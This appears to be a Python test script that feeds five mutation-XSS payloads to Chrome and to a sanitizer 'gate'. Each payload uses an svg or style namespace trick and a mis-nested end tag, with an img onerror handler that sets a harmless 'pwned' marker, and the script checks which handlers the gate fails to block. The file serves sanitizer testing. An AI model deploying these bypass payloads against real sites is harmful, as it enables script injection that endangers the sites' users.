"""B1 browser side: Chrome runs every handler the gate misses in b1_endtag_special_scope.py."""
from _chrome import run
from _gate import show
P_SVG = '<style><img src=x onerror=document.body.dataset.pwned=1></style>'
P_HTML = '<style><a title="</style><img src=x onerror=document.body.dataset.pwned=1>"></a></style>'
HEAD = '<!doctype html><html><head><meta charset="utf-8"><title>t</title></head><body>'
cases = {
    "span_over_div": '<span><div><svg viewBox="0 0 1 1"></span>' + P_SVG,
    "div_over_td": '<div><table><tr><td><svg viewBox="0 0 1 1"></div>' + P_SVG,
    "body_endtag": '<svg viewBox="0 0 1 1"></body>' + P_SVG,
    "h1_closes_h2": '<h2><svg viewBox="0 0 1 1"></h1>' + P_HTML,
    "b_over_div_adoption": '<b><div><svg viewBox="0 0 1 1"></b>' + P_SVG,
}
for name, body in cases.items():
    page = HEAD + body + '</body></html>'
    r = run(page)
    rep = show(name + " gate", page)
    print(f"   chrome handler ran: {r['pwned']}")
